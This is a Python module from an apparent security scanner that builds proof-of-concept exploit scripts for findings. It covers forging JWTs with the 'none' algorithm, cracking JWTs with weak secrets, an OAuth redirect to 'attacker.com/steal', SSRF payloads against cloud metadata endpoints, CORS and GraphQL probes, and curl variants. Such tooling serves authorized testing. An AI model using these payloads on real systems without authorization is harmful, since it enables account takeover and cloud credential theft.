"""
PoC (Proof of Concept) Generator Service

Generates exploit PoCs for discovered vulnerabilities
"""
from typing import Dict, Any, Optional
import json

from ..models.findings import FindingData
from ..models.schemas import VulnerabilityModule
from ..utils.logger import get_logger

logger = get_logger("poc_generator")


class PoCGenerator:
    """Generate proof-of-concept exploits"""
    
    def generate(
        self, 
        finding: FindingData, 
        format: str = "python"
    ) -> str:
        """
        Generate PoC for a finding
        
        Args:
            finding: The vulnerability finding
            format: Output format (python, curl)
            
        Returns:
            Generated PoC code
        """
        if format == "curl":
            return self._generate_curl_poc(finding)
        else:
            return self._generate_python_poc(finding)
    
    def _generate_python_poc(self, finding: FindingData) -> str:
        """Generate Python PoC"""
        module = finding.module.value if hasattr(finding.module, 'value') else finding.module
        affected_url = finding.affected_url
        evidence = finding.evidence
        
        if module == "jwt":
            return self._generate_jwt_poc(finding, affected_url, evidence)
        elif module == "oauth":
            return self._generate_oauth_poc(finding, affected_url, evidence)
        elif module == "ssrf":
            return self._generate_ssrf_poc(finding, affected_url, evidence)
        elif module == "cors":
            return self._generate_cors_poc(finding, affected_url, evidence)
        elif module == "graphql":
            return self._generate_graphql_poc(finding, affected_url, evidence)
        else:
            return self._generate_generic_poc(finding, affected_url)
    
    def _generate_jwt_poc(self, finding: FindingData, url: str, evidence: Dict) -> str:
        """Generate JWT exploitation PoC"""
        title = finding.title.lower()
        
        if "none algorithm" in title:
            return f'''#!/usr/bin/env python3
"""
JWT None Algorithm Exploitation PoC
Severity: {finding.severity.value if hasattr(finding.severity, 'value') else finding.severity}
"""
import jwt
import requests

# Target URL
TARGET_URL = "{url}"

# Generate token with 'none' algorithm
def create_none_algorithm_token():
    payload = {{"user": "admin", "role": "admin"}}
    # Create token with 'none' algorithm (bypasses signature)
    token = jwt.encode(payload, "", algorithm="none")
    return token

# Exploit
token = create_none_algorithm_token()
print(f"Generated JWT with 'none' algorithm: {{token}}")

# Use the token in requests
headers = {{
    "Authorization": f"Bearer {{token}}"
}}

response = requests.get(TARGET_URL, headers=headers)
print(f"Response Status: {{response.status_code}}")
print(f"Response Body: {{response.text[:500]}}")
'''
        
        elif "weak secret" in title:
            return f'''#!/usr/bin/env python3
"""
JWT Weak Secret Exploitation PoC
Severity: {finding.severity.value if hasattr(finding.severity, 'value') else finding.severity}
"""
import jwt
import requests

TARGET_URL = "{url}"
# Known weak secrets to try
SECRETS = ["secret", "key", "password", "admin", "jwt", "token"]

# Token from the application (capture from cookie/header)
TOKEN = "REPLACE_WITH_CAPTURED_TOKEN"

def try_decrypt_token(secret):
    try:
        decoded = jwt.decode(TOKEN, secret, algorithms=["HS256"])
        return decoded
    except:
        return None

print("Trying to crack JWT with common secrets...")
for secret in SECRETS:
    result = try_decrypt_token(secret)
    if result:
        print(f"[!] Secret found: {{secret}}")
        print(f"    Decoded payload: {{result}}")
        break
'''
        
        else:
            return self._generate_generic_poc(finding, url)
    
    def _generate_oauth_poc(self, finding: FindingData, url: str, evidence: Dict) -> str:
        """Generate OAuth exploitation PoC"""
        return f'''#!/usr/bin/env python3
"""
OAuth Vulnerability Exploitation PoC
Severity: {finding.severity.value if hasattr(finding.severity, 'value') else finding.severity}
Title: {finding.title}
"""
import requests
import urllib.parse

TARGET_URL = "{url}"

# Test redirect_uri validation bypass
def test_redirect_uri():
    malicious_redirect = "https://attacker.com/steal"
    
    params = {{
        "client_id": "victim_client_id",
        "redirect_uri": malicious_redirect,
        "response_type": "code",
        "scope": "openid profile email",
        "state": "random_state_value"
    }}
    
    auth_url = f"{{TARGET_URL}}?{{urllib.parse.urlencode(params)}}"
    print(f"Testing malicious authorization URL:")
    print(f"{{auth_url}}")
    
    response = requests.get(auth_url, allow_redirects=False)
    print(f"Status: {{response.status_code}}")
    print(f"Location header: {{response.headers.get('Location', 'N/A')}}")

if __name__ == "__main__":
    test_redirect_uri()
'''
    
    def _generate_ssrf_poc(self, finding: FindingData, url: str, evidence: Dict) -> str:
        """Generate SSRF exploitation PoC"""
        return f'''#!/usr/bin/env python3
"""
SSRF Exploitation PoC
Severity: {finding.severity.value if hasattr(finding.severity, 'value') else finding.severity}
"""
import requests
import urllib.parse

TARGET_URL = "{url}"

# SSRF payloads to test
SSRF_PAYLOADS = [
    "http://localhost/",
    "http://127.0.0.1/",
    "http://169.254.169.254/latest/meta-data/",  # AWS metadata
    "http://metadata.google.internal/computeMetadata/v1/",  # GCP metadata
]

def test_ssrf(payload):
    params = {{"url": payload}}
    
    print(f"Testing SSRF with: {{payload}}")
    
    try:
        response = requests.get(TARGET_URL, params=params, timeout=10)
        print(f"Status: {{response.status_code}}")
        
        if "meta-data" in response.text or "computeMetadata" in response.text:
            print("[!] Cloud metadata accessible!")
            print(f"Response preview: {{response.text[:500]}}")
        
        return response
    except Exception as e:
        print(f"Error: {{e}}")
        return None

if __name__ == "__main__":
    for payload in SSRF_PAYLOADS:
        test_ssrf(payload)
'''
    
    def _generate_cors_poc(self, finding: FindingData, url: str, evidence: Dict) -> str:
        """Generate CORS exploitation PoC"""
        return f'''#!/usr/bin/env python3
"""
CORS Misconfiguration Exploitation PoC
Severity: {finding.severity.value if hasattr(finding.severity, 'value') else finding.severity}
"""
import requests

TARGET_URL = "{url}"

# Malicious origin
MALICIOUS_ORIGIN = "https://attacker.com"

def test_cors():
    headers = {{
        "Origin": MALICIOUS_ORIGIN
    }}
    
    print(f"Testing CORS with malicious origin: {{MALICIOUS_ORIGIN}}")
    
    response = requests.get(TARGET_URL, headers=headers)
    
    print(f"Status: {{response.status_code}}")
    print(f"Access-Control-Allow-Origin: {{response.headers.get('Access-Control-Allow-Origin', 'N/A')}}")
    print(f"Access-Control-Allow-Credentials: {{response.headers.get('Access-Control-Allow-Credentials', 'N/A')}}")
    
    if response.headers.get('Access-Control-Allow-Origin') == MALICIOUS_ORIGIN:
        print("[!] CORS vulnerability confirmed!")
        print("An attacker can access this resource from their domain.")

if __name__ == "__main__":
    test_cors()
'''
    
    def _generate_graphql_poc(self, finding: FindingData, url: str, evidence: Dict) -> str:
        """Generate GraphQL exploitation PoC"""
        return f'''#!/usr/bin/env python3
"""
GraphQL Vulnerability Exploitation PoC
Severity: {finding.severity.value if hasattr(finding.severity, 'value') else finding.severity}
"""
import requests

TARGET_URL = "{url}"

# Introspection query
INTROSPECTION_QUERY = """
{{
  __schema {{
    queryType {{ name }}
    mutationType {{ name }}
    types {{
      name
      kind
      fields {{
        name
        type {{ name }}
      }}
    }}
  }}
}}
"""

def test_introspection():
    print("Testing GraphQL introspection...")
    
    response = requests.post(
        TARGET_URL,
        json={{"query": INTROSPECTION_QUERY}}
    )
    
    if response.status_code == 200:
        try:
            data = response.json()
            if "data" in data and data["data"]:
                print("[!] Introspection enabled - Full schema exposed!")
                print(f"Query type: {{data['data'].get('__schema', {{}}).get('queryType', {{}})}}")
        except:
            pass

def test_batch_query():
    print("\\nTesting batch query attack...")
    
    queries = [
        {{"query": "{{ __typename }}"}},
        {{"query": "{{ __typename }}"}},
        {{"query": "{{ __typename }}"}},
        {{"query": "{{ __typename }}"}},
        {{"query": "{{ __typename }}"}},
    ]
    
    response = requests.post(TARGET_URL, json=queries)
    print(f"Status: {{response.status_code}}")
    
    if response.status_code == 200:
        print("[!] Batch queries allowed - can bypass rate limits!")

if __name__ == "__main__":
    test_introspection()
    test_batch_query()
'''
    
    def _generate_generic_poc(self, finding: FindingData, url: str) -> str:
        """Generate generic PoC"""
        return f'''#!/usr/bin/env python3
"""
Generic Vulnerability PoC
Severity: {finding.severity.value if hasattr(finding.severity, 'value') else finding.severity}
Title: {finding.title}

Description:
{finding.description}
"""
import requests

TARGET_URL = "{url}"

def exploit():
    print(f"Exploiting: {{TARGET_URL}}")
    print(f"Vulnerability: {{finding.title}}")
    
    # Add your exploitation code here
    response = requests.get(TARGET_URL)
    print(f"Status: {{response.status_code}}")
    print(f"Response: {{response.text[:500]}}")

if __name__ == "__main__":
    exploit()
'''
    
    def _generate_curl_poc(self, finding: FindingData) -> str:
        """Generate curl PoC"""
        url = finding.affected_url
        
        # Try to extract relevant info from evidence
        module = finding.module.value if hasattr(finding.module, 'value') else finding.module
        
        if module == "jwt":
            return f'''# JWT Exploitation (manual steps):
# 1. Capture JWT token from cookie/header
# 2. Modify token algorithm to "none" or crack weak secret
# 3. Use modified token:
curl -H "Authorization: Bearer <token>" {url}
'''
        elif module == "cors":
            return f'''# CORS Exploitation:
curl -H "Origin: https://attacker.com" -v {url}
# Check Access-Control-Allow-Origin header
'''
        else:
            return f'''# Basic request to {url}:
curl -v {url}
'''


poc_generator = PoCGenerator()

